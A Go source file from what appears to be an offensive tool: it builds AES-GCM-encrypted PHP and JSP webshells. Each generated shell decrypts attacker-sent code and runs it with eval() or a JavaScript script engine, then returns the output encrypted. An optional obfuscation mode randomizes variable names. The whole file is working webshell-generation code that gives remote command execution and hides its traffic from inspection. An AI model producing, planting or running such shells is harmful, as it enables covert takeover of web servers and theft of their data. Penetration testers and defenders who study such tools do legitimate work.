package webshell

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"path"
	"strings"
)

// GenerateOptions controls webshell generation.
type GenerateOptions struct {
	Obfuscate bool   `json:"obfuscate,omitempty"`
	Filename  string `json:"filename,omitempty"`
}

// GeneratedShell is a freshly generated encrypted webshell. The plaintext key
// is returned to the caller once (KeyB64) and should be stored encrypted.
type GeneratedShell struct {
	Kind      string `json:"kind"`
	Lang      string `json:"lang"`
	Filename  string `json:"filename"`
	Content   string `json:"content"`
	KeyB64    string `json:"key_b64"`
	KeyDigest string `json:"key_digest"`
}

// Generate creates an AES-256-GCM encrypted PHP or JSP shell with a fresh
// random 32-byte key.
func Generate(kind string, opts GenerateOptions) (GeneratedShell, error) {
	key := make([]byte, 32)
	if _, err := rand.Read(key); err != nil {
		return GeneratedShell{}, err
	}
	return GenerateWithKey(kind, opts, key)
}

// GenerateWithKey is Generate with a caller-supplied 32-byte key (tests).
func GenerateWithKey(kind string, opts GenerateOptions, key []byte) (GeneratedShell, error) {
	if len(key) != 32 {
		return GeneratedShell{}, errors.New("密钥长度必须为 32 字节")
	}
	k := strings.ToLower(strings.TrimSpace(kind))
	keyB64 := base64.StdEncoding.EncodeToString(key)
	digest := sha256.Sum256(key)
	out := GeneratedShell{
		Kind:      k,
		KeyB64:    keyB64,
		KeyDigest: hex.EncodeToString(digest[:]),
	}
	switch k {
	case "php", KindPHPEnc:
		out.Kind = KindPHPEnc
		out.Lang = "php"
		out.Filename = normalizeFilename(opts.Filename, "shell.php")
		out.Content = genPHPEncShell(keyB64, opts.Obfuscate)
	case "jsp", KindJSPEnc:
		out.Kind = KindJSPEnc
		out.Lang = "jsp"
		out.Filename = normalizeFilename(opts.Filename, "shell.jsp")
		out.Content = genJSPEncShell(keyB64, opts.Obfuscate)
	default:
		return GeneratedShell{}, fmt.Errorf("不支持的生成类型: %s（支持 php / jsp）", kind)
	}
	return out, nil
}

func normalizeFilename(name, def string) string {
	name = strings.TrimSpace(name)
	if name == "" {
		return def
	}
	name = path.Base(strings.ReplaceAll(name, "\\", "/"))
	if name == "." || name == "/" || name == "" {
		return def
	}
	if !strings.Contains(name, ".") {
		if strings.HasSuffix(def, ".jsp") {
			name += ".jsp"
		} else {
			name += ".php"
		}
	}
	return name
}

func genPHPEncShell(keyB64 string, obfuscate bool) string {
	// Request/response packets are encrypted with AES-256-GCM when available
	// (base64(nonce[12] || ciphertext || tag[16])) and automatically fall back to
	// AES-256-CBC + HMAC-SHA256 (base64(iv[16] || hmac[32] || ciphertext)) on
	// older PHP builds without GCM support. Variable names are randomized when
	// obfuscation is enabled.
	name := func(base string) string {
		if !obfuscate {
			return base
		}
		return randomHex(2) + base
	}
	v := func(base string) string { return "$" + name(base) }
	k, raw, code, useGcm := v("k"), v("raw"), v("code"), v("useGcm")
	nonce, tag, ct, iv, mac := v("nonce"), v("tag"), v("ct"), v("iv"), v("mac")
	var b strings.Builder
	b.WriteString("<?php\n")
	if obfuscate {
		b.WriteString("/* " + randomHex(6) + " */\n")
	}
	fmt.Fprintf(&b, "%s=base64_decode('%s');\n", k, keyB64)
	fmt.Fprintf(&b, "%s=@base64_decode(@file_get_contents('php://input'));\n", raw)
	fmt.Fprintf(&b, "if(!is_string(%s)||strlen(%s)<29){exit;}\n", raw, raw)
	fmt.Fprintf(&b, "%s=false;%s=false;\n", code, useGcm)
	fmt.Fprintf(&b, "if(function_exists('openssl_get_cipher_methods')&&in_array('aes-256-gcm',@openssl_get_cipher_methods())){\n")
	fmt.Fprintf(&b, "%s=substr(%s,0,12);%s=substr(%s,-16);%s=substr(%s,12,strlen(%s)-28);\n", nonce, raw, tag, raw, ct, raw, raw)
	fmt.Fprintf(&b, "%s=@openssl_decrypt(%s,'aes-256-gcm',%s,OPENSSL_RAW_DATA,%s,%s);\n", code, ct, k, nonce, tag)
	fmt.Fprintf(&b, "if(%s!==false){%s=true;}\n}\n", code, useGcm)
	fmt.Fprintf(&b, "if(%s===false&&strlen(%s)>=48&&function_exists('openssl_decrypt')){\n", code, raw)
	fmt.Fprintf(&b, "%s=substr(%s,0,16);%s=substr(%s,16,32);%s=substr(%s,48);\n", iv, raw, mac, raw, ct, raw)
	fmt.Fprintf(&b, "if(hash_equals(hash_hmac('sha256',%s.%s,%s,true),%s)){%s=@openssl_decrypt(%s,'aes-256-cbc',%s,OPENSSL_RAW_DATA,%s);}\n}\n",
		iv, ct, k, mac, code, ct, k, iv)
	fmt.Fprintf(&b, "if(%s===false){exit;}\n", code)
	b.WriteString("ob_start();\n")
	fmt.Fprintf(&b, "register_shutdown_function(function() use (%s,%s){$__o=ob_get_clean();if(%s){$__n=random_bytes(12);$__t='';$__c=openssl_encrypt($__o,'aes-256-gcm',%s,OPENSSL_RAW_DATA,$__n,$__t);if($__c!==false){echo base64_encode($__n.$__c.$__t);return;}}$__i=random_bytes(16);$__c=openssl_encrypt($__o,'aes-256-cbc',%s,OPENSSL_RAW_DATA,$__i);$__m=hash_hmac('sha256',$__i.$__c,%s,true);echo base64_encode($__i.$__m.$__c);});\n",
		k, useGcm, useGcm, k, k, k)
	fmt.Fprintf(&b, "eval(%s);\n", code)
	return b.String()
}

func genJSPEncShell(keyB64 string, obfuscate bool) string {
	obf := ""
	if obfuscate {
		obf = "/* " + randomHex(6) + " */"
	}
	return `<%@ page contentType="text/plain;charset=UTF-8" import="javax.crypto.*,javax.crypto.spec.*,javax.script.*,java.io.*,java.util.*,java.security.*,java.nio.charset.StandardCharsets" %>` + obf + `<%
try {
String __kb="` + keyB64 + `";
byte[] __key=Base64.getDecoder().decode(__kb);
StringBuilder __body=new StringBuilder();
BufferedReader __br=request.getReader();
char[] __buf=new char[4096];int __n;
while((__n=__br.read(__buf))!=-1){__body.append(__buf,0,__n);}
byte[] __raw;
try{__raw=Base64.getDecoder().decode(__body.toString().trim());}catch(Exception e){return;}
if(__raw.length<29){return;}
byte[] __nonce=Arrays.copyOfRange(__raw,0,12);
byte[] __rest=Arrays.copyOfRange(__raw,12,__raw.length);
Cipher __dec=Cipher.getInstance("AES/GCM/NoPadding");
__dec.init(Cipher.DECRYPT_MODE,new SecretKeySpec(__key,"AES"),new GCMParameterSpec(128,__nonce));
String __code=new String(__dec.doFinal(__rest),StandardCharsets.UTF_8);
StringWriter __sw=new StringWriter();
PrintWriter __pw=new PrintWriter(__sw);
ScriptEngine __eng=new ScriptEngineManager().getEngineByName("js");
if(__eng==null){return;}
__eng.put("request",request);__eng.put("response",response);__eng.put("__out",__pw);
try{__eng.eval(__code);}catch(Exception __e){__pw.print("ERROR:// "+__e.toString());}
__pw.flush();
byte[] __nn=new byte[12];new SecureRandom().nextBytes(__nn);
Cipher __enc=Cipher.getInstance("AES/GCM/NoPadding");
__enc.init(Cipher.ENCRYPT_MODE,new SecretKeySpec(__key,"AES"),new GCMParameterSpec(128,__nn));
byte[] __ct=__enc.doFinal(__sw.toString().getBytes(StandardCharsets.UTF_8));
ByteArrayOutputStream __baos=new ByteArrayOutputStream();
__baos.write(__nn);__baos.write(__ct);
out.print(Base64.getEncoder().encodeToString(__baos.toByteArray()));
} catch (Exception __ex) {}
%>`
}
